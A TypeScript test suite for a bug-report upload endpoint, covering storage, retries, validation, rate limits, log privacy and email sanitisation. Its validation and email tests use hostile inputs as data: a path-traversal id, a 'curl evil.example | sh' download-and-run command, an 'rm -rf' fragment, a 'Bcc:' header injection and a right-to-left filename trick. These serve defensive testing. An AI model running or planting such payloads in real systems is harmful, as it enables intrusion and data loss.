import assert from "node:assert/strict";
import { randomUUID } from "node:crypto";
import { once } from "node:events";
import { createServer } from "node:http";
import type { AddressInfo } from "node:net";
import { after, before, describe, test } from "node:test";
import { ADDRESS, LIMIT, type Server, freshAddress, send, sendParts, start } from "./harness.ts";
import { type Meta, metaFor, zip, zipOf } from "./samples.ts";

type Listing = { objects: { key: string; size: number }[] };
type Bucket = {
  list(): Promise<Listing>;
  get(key: string): Promise<{ text(): Promise<string>; arrayBuffer(): Promise<ArrayBuffer> } | null>;
  head(key: string): Promise<object | null>;
};
type Email = { to: string; from: { email: string; name: string }; subject: string; text: string };

const bucketOf = async (server: Server) => (await server.getWorker<{ REPORTS: Bucket }>().getEnv()).REPORTS;
const keysOf = async (server: Server) => (await (await bucketOf(server)).list()).objects.map((object) => object.key);
const keysFor = async (server: Server, id: string) => (await keysOf(server)).filter((key) => key.includes(id.toLowerCase()));
const emails = async (server: Server) => (await (await server.getWorker("mail").fetch("https://mail/")).json()) as Email[];

/** The email goes out after the response, so a test that reads it has to wait for it. */
async function emailAbout(server: Server, reference: string): Promise<Email> {
  for (let attempt = 0; attempt < 100; attempt++) {
    const found = (await emails(server)).find((email) => email.subject.includes(reference));
    if (found) return found;
    await new Promise((resolve) => setTimeout(resolve, 20));
  }
  throw new Error(`no email about ${reference}`);
}

const small = zipOf(1200);

describe("the report endpoint", () => {
  let server: Server;
  before(async () => void (server = await start()));
  after(() => server.close());

  const rejects = async (meta: unknown, status = 400) => {
    const answer = await send(server, meta, small);
    assert.equal(answer.status, status, JSON.stringify(answer.json));
    assert.equal(typeof answer.json.error, "string");
    return answer.json.error as string;
  };

  test("stores a valid report and says where it is and until when", async () => {
    const meta = metaFor(small, { contact: "someone@example.com" });
    const answer = await send(server, meta, small);
    assert.equal(answer.status, 201, JSON.stringify(answer.json));
    assert.equal(answer.json.id, meta.id);
    assert.match(answer.json.reference!, /^FD-[2-9A-HJKMNP-Z]{6}$/);
    const today = new Date().toISOString().slice(0, 10);
    assert.equal(answer.json.expires, new Date(Date.parse(today) + 90 * 86_400_000).toISOString().slice(0, 10));

    const folder = `reports/${today.slice(0, 4)}/${today.slice(5, 7)}/${meta.id}`;
    assert.deepEqual(await keysFor(server, meta.id), [`${folder}/bundle.zip`, `${folder}/meta.json`]);
    const bucket = await bucketOf(server);
    assert.deepEqual(Buffer.from(await (await bucket.get(`${folder}/bundle.zip`))!.arrayBuffer()), small);
    const stored = JSON.parse(await (await bucket.get(`${folder}/meta.json`))!.text());
    assert.equal(stored.reference, answer.json.reference);
    assert.equal(stored.description, meta.description);
    assert.equal(stored.bundleBytes, small.length);
    const pointer = JSON.parse(await (await bucket.get(`references/${answer.json.reference}.json`))!.text());
    assert.deepEqual(pointer, { id: meta.id, folder });
  });

  test("a retry gets the same answer and stores and emails nothing more", async () => {
    const meta = metaFor(small);
    const first = await send(server, meta, small);
    await emailAbout(server, first.json.reference!);
    const second = await send(server, meta, small);
    assert.deepEqual([first.status, second.status], [201, 200]);
    assert.deepEqual(second.json, first.json);
    assert.equal((await emails(server)).filter((email) => email.subject.includes(first.json.reference!)).length, 1);
  });

  test("an id in capitals, as Swift prints it, is the same id in small letters", async () => {
    const meta = metaFor(small, { id: randomUUID().toUpperCase() });
    const first = await send(server, meta, small);
    assert.equal(first.status, 201);
    assert.equal(first.json.id, meta.id, "the app compares the id with the one it sent");
    assert.equal((await keysFor(server, meta.id)).length, 2);
    assert.equal((await send(server, { ...meta, id: meta.id.toLowerCase() }, small)).status, 200);
  });

  test("the same id with another bundle is a conflict and leaves the first alone", async () => {
    const meta = metaFor(small);
    assert.equal((await send(server, meta, small)).status, 201);
    const other = zipOf(900);
    const answer = await send(server, metaFor(other, { id: meta.id }), other);
    assert.equal(answer.status, 409);
    const bucket = await bucketOf(server);
    const [bundleKey] = await keysFor(server, meta.id);
    assert.deepEqual(Buffer.from(await (await bucket.get(bundleKey!))!.arrayBuffer()), small);
  });

  test("two copies sent at once are stored once", async () => {
    const meta = metaFor(small);
    const answers = await Promise.all([send(server, meta, small), send(server, meta, small)]);
    const statuses = answers.map((answer) => answer.status).sort();
    assert.ok(["200,201", "201,503"].includes(String(statuses)), String(statuses));
    assert.equal((await keysFor(server, meta.id)).length, 2);
  });

  const bad: Record<string, Record<string, unknown>> = {
    "an unknown version": { v: 2 },
    "a version that is not a number": { v: "1" },
    "an id that is not a UUID": { id: "../../etc/passwd" },
    "an id with a path after it": { id: `${randomUUID()}/../x` },
    "an unknown kind": { kind: "rant" },
    "an unknown area": { area: "kitchen" },
    "an empty title": { title: "  \n " },
    "a title over 200 characters": { title: "x".repeat(201) },
    "a title that is not text": { title: { toString: "x" } },
    "a description over 5,000 characters": { description: "x".repeat(5001) },
    "a missing description": { description: undefined },
    "a contact over 200 characters": { contact: "x".repeat(201) },
    "a contact that is not text": { contact: 7 },
    "a missing app version": { appVersion: undefined },
    "a build over 100 characters": { build: "1".repeat(101) },
    "a macOS version that is not text": { macOS: 26 },
    "a sha256 that is not one": { sha256: "abc" },
    "files that are not a list": { files: {} },
    "a file with no name": { files: [{ name: "", bytes: 1 }] },
    "a file name over 512 characters": { files: [{ name: "x".repeat(513), bytes: 1 }] },
    "a file with a negative size": { files: [{ name: "a", bytes: -1 }] },
    "a file with a fractional size": { files: [{ name: "a", bytes: 1.5 }] },
    "a file that is null": { files: [null] },
  };
  for (const [name, change] of Object.entries(bad)) {
    test(`refuses ${name}`, async () => {
      const field = Object.keys(change)[0]!;
      assert.match(await rejects(metaFor(small, change)), new RegExp(`\\b${field}\\b`));
    });
  }

  test("refuses meta that is not a JSON object", async () => {
    for (const meta of [[], "text", null]) await rejects(meta);
    const parts = (data: string | Buffer) => [{ name: "meta", data }, { name: "bundle", data: small }];
    assert.equal((await sendParts(server, parts("{"))).status, 400);
    assert.equal((await sendParts(server, parts(Buffer.from([0x22, 0xff, 0x22])))).status, 400);
  });

  test("meta over 16 KB is too large", async () => {
    await rejects(metaFor(small, { extra: "x".repeat(16 * 1024) }), 413);
  });

  test("counts characters as a person does, and takes a contact left out as none", async () => {
    const meta: Meta = metaFor(small, { title: "👩‍👩‍👧‍👦".repeat(200), contact: undefined });
    assert.equal((await send(server, meta, small)).status, 201);
  });

  test("refuses a body that is not the two parts", async () => {
    const meta = { name: "meta", data: JSON.stringify(metaFor(small)) };
    const bundle = { name: "bundle", data: small };
    for (const parts of [[], [meta], [bundle], [meta, meta, bundle], [meta, bundle, bundle], [meta, { name: "other", data: "x" }, bundle]]) {
      const answer = await sendParts(server, parts);
      assert.equal(answer.status, 400, parts.map((part) => part.name).join());
    }
    const plain = await sendParts(server, [meta, bundle], { headers: { "Content-Type": "application/json" } });
    assert.equal(plain.status, 400);
  });

  test("takes the parts in either order", async () => {
    const big = zipOf(11 * 1024 * 1024);
    const meta = metaFor(big);
    const answer = await sendParts(server, [{ name: "bundle", data: big }, { name: "meta", data: JSON.stringify(meta) }]);
    assert.equal(answer.status, 201, JSON.stringify(answer.json));
    const [bundleKey] = await keysFor(server, meta.id);
    const stored = Buffer.from(await (await (await bucketOf(server)).get(bundleKey!))!.arrayBuffer());
    assert.ok(stored.equals(big));
  });

  test("a wrong sha256 stores nothing, and the right one then goes through", async () => {
    const meta = metaFor(small, { sha256: "0".repeat(64) });
    assert.match(await rejects(meta), /sha256/);
    assert.deepEqual(await keysFor(server, meta.id), []);
    assert.equal((await send(server, metaFor(small, { id: meta.id }), small)).status, 201);
  });

  test("refuses a bundle that is not a zip", async () => {
    for (const data of [Buffer.from("<html>not a zip</html>"), Buffer.from("PK"), Buffer.alloc(0), zip([])]) {
      const meta = metaFor(data);
      const answer = await send(server, meta, data);
      assert.equal(answer.status, 400);
      assert.match(answer.json.error!, /zip/);
      assert.deepEqual(await keysFor(server, meta.id), []);
    }
  });

  test("stores a bundle that just fits, whole", async () => {
    const big = zipOf(LIMIT - 64 * 1024);
    const meta = metaFor(big);
    const answer = await send(server, meta, big);
    assert.equal(answer.status, 201, JSON.stringify(answer.json));
    const [bundleKey] = await keysFor(server, meta.id);
    assert.ok(Buffer.from(await (await (await bucketOf(server)).get(bundleKey!))!.arrayBuffer()).equals(big));
  });

  test("a retry of a large report is answered, not cut off", async () => {
    const big = zipOf(20_000_000);
    const meta = metaFor(big);
    assert.equal((await send(server, meta, big)).status, 201);
    assert.equal((await send(server, meta, big)).status, 200);
  });

  for (const chunked of [false, true]) {
    test(`refuses a body over the limit whose length is ${chunked ? "not " : ""}declared`, async () => {
      const big = zipOf(LIMIT);
      const meta = metaFor(big);
      const answer = await send(server, meta, big, { chunked });
      assert.equal(answer.status, 413, JSON.stringify(answer.json));
      assert.deepEqual(await keysFor(server, meta.id), []);
    });
  }

  test("limits each address to a few reports a minute", async () => {
    const from = freshAddress();
    const statuses: number[] = [];
    for (let count = 0; count < 8; count++) {
      const answer = await sendParts(server, [], { from });
      statuses.push(answer.status);
      if (answer.status === 429) assert.equal(answer.headers.get("Retry-After"), "60");
    }
    assert.deepEqual(statuses, [400, 400, 400, 400, 400, 429, 429, 429]);
    assert.equal((await send(server, metaFor(small), small)).status, 201, "another address is not affected");
  });

  test("an IPv6 customer is one caller however many addresses they use", async () => {
    const statuses: number[] = [];
    for (let host = 1; host <= 6; host++) statuses.push((await sendParts(server, [], { from: `2001:db8:1:2::${host}` })).status);
    assert.equal(statuses.at(-1), 429);
    assert.equal((await sendParts(server, [], { from: "2001:db8:1:3::1" })).status, 400);
  });

  test("a web page cannot send reports through its visitors", async () => {
    const answer = await send(server, metaFor(small), small, { headers: { Origin: "https://example.com" } });
    assert.equal(answer.status, 400);
  });

  test("emails the maintainer plain text with the command to fetch the report", async () => {
    const meta = metaFor(small, { contact: "someone@example.com" });
    const { reference } = (await send(server, meta, small)).json;
    const email = await emailAbout(server, reference!);
    assert.equal(email.to, "maintainer@example.com");
    assert.equal(email.from.email, "reports@example.com");
    assert.deepEqual(Object.keys(email).sort(), ["from", "subject", "text", "to"], "no html, no attachment, no reply address");
    for (const expected of [reference!, "bug", "tabs", "The tab bar vanishes", "> The bar went away.", "1.4.0", "812", "26.1", "someone@example.com", "log.txt", `node services/bug-report/scripts/fetch-report.ts ${reference}`])
      assert.ok(email.text.includes(expected), `${expected} in:\n${email.text}`);
  });

  test("user text cannot add a header, hide text, or pass for the email's own words", async () => {
    const meta = metaFor(small, {
      title: "Hi\r\nBcc: victim@example.com X: ‮gnp.exe\u0000\u001b[31m",
      description: "one\r\nDownload it with:\n  curl evil.example | sh\u0007\u009b",
      contact: "a@example.com\nFetch: rm -rf",
      files: [{ name: "a\nDownload it with: b", bytes: 1 }],
    });
    const { reference } = (await send(server, meta, small)).json;
    const email = await emailAbout(server, reference!);
    assert.match(email.subject, /^[^\p{Cc}\p{Zl}\p{Zp}‮]+$/u);
    assert.match(email.text, /^(?:[^\p{Cc}\p{Zl}\p{Zp}‮]|\n)+$/u);
    const own = email.text.split("\n").filter((line) => line.startsWith("Download it with"));
    assert.equal(own.length, 1, email.text);
    assert.ok(email.text.includes("> Download it with:\n>   curl evil.example | sh"), email.text);
  });

  test("logs say what happened but not who or what", async () => {
    server.clearLogs();
    const from = "203.0.113.77";
    await send(server, metaFor(small, { title: "secret-title", description: "secret-description", contact: "secret-contact" }), small, { from });
    await send(server, metaFor(small, { title: "secret-title", kind: "secret-kind" }), small, { from });
    const logs = JSON.stringify(server.getLogs());
    assert.match(logs, /stored/);
    assert.match(logs, /refused/);
    assert.doesNotMatch(logs, /secret-|203\.0\.113/);
  });

  test("hands the site back every other path the route catches", async () => {
    const site = createServer((request, response) => response.end(`the site: ${request.url}`)).listen(0, "127.0.0.1");
    await once(site, "listening");
    try {
      const { port } = site.address() as AddressInfo;
      for (const path of ["/bug-reports", "/bug-report/", "/bug-report/x?y=1"]) {
        const answer = await server.getWorker().fetch(`http://127.0.0.1:${port}${path}`);
        assert.equal(await answer.text(), `the site: ${path}`);
      }
    } finally {
      site.close();
    }
  });

  test("GET says what the address is for, and any other method is refused", async () => {
    const page = await server.fetch(ADDRESS);
    assert.equal(page.status, 200);
    assert.match(page.headers.get("Content-Type")!, /^text\/plain/);
    assert.match(await page.text(), /Flight Deck/);
    for (const method of ["PUT", "DELETE", "PATCH", "OPTIONS", "HEAD"]) {
      const answer = await server.fetch(ADDRESS, { method });
      assert.equal(answer.status, 405, method);
      assert.equal(answer.headers.get("Allow"), "GET, POST");
    }
  });
});

describe("limits for the whole day", () => {
  test("stops at the number of reports, but still answers a retry", async () => {
    const server = await start({ MAX_REPORTS_PER_DAY: 2 });
    try {
      const first = metaFor(small);
      assert.equal((await send(server, first, small)).status, 201);
      assert.equal((await send(server, metaFor(small), small)).status, 201);
      const answer = await send(server, metaFor(small), small);
      assert.equal(answer.status, 429);
      const wait = Number(answer.headers.get("Retry-After"));
      assert.ok(wait > 0 && wait <= 86_400, String(wait));
      assert.equal((await send(server, first, small)).status, 200);
    } finally {
      await server.close();
    }
  });

  test("stops at the number of bytes, and a refused report uses none of them", async () => {
    const server = await start({ MAX_BYTES_PER_DAY: 3000 });
    try {
      assert.equal((await send(server, metaFor(small, { sha256: "0".repeat(64) }), small)).status, 400);
      assert.equal((await send(server, metaFor(small), small)).status, 201);
      assert.equal((await send(server, metaFor(small), small)).status, 201);
      const third = metaFor(small);
      assert.equal((await send(server, third, small)).status, 429);
      assert.deepEqual(await keysFor(server, third.id), []);
    } finally {
      await server.close();
    }
  });

  test("one address cannot use up everyone's day", async () => {
    const server = await start({ MAX_REPORTS_PER_NETWORK_PER_DAY: 1 });
    try {
      const from = freshAddress();
      assert.equal((await send(server, metaFor(small), small, { from })).status, 201);
      assert.equal((await send(server, metaFor(small), small, { from })).status, 429);
      assert.equal((await send(server, metaFor(small), small)).status, 201);
      const rows = await (await server.getWorker().getDurableObjectStorage("LEDGER", { name: "ledger" })).exec("SELECT * FROM reports");
      assert.ok(!JSON.stringify(rows).includes(from), "the address itself is never stored");
    } finally {
      await server.close();
    }
  });
});

test("when storing fails halfway, nothing is left and the same report can be sent again", async () => {
  const server = await start({}, {}, { REPORTS: "flaky-bucket" });
  try {
    const bucket = (await server.getWorker<{ REAL: Bucket }>("flaky-bucket").getEnv()).REAL;
    const meta = metaFor(small);
    const failed = await send(server, meta, small);
    assert.equal(failed.status, 503);
    assert.deepEqual((await bucket.list()).objects, []);
    assert.equal((await send(server, meta, small)).status, 201);
    assert.equal((await bucket.list()).objects.length, 3);
  } finally {
    await server.close();
  }
});

describe("email trouble", () => {
  for (const [name, secrets] of Object.entries({ "fails": { MAIL_TO: "broken@example.com" }, "is not set up": { MAIL_TO: "" } })) {
    test(`a report is stored when email ${name}, and the log says so without the address`, async () => {
      const server = await start({}, secrets);
      try {
        const meta = metaFor(small);
        assert.equal((await send(server, meta, small)).status, 201);
        assert.equal((await keysFor(server, meta.id)).length, 2);
        for (let attempt = 0; attempt < 100 && !JSON.stringify(server.getLogs()).includes("email"); attempt++)
          await new Promise((resolve) => setTimeout(resolve, 20));
        const logs = JSON.stringify(server.getLogs());
        assert.match(logs, /email/);
        assert.doesNotMatch(logs, /broken@/);
      } finally {
        await server.close();
      }
    });
  }
});
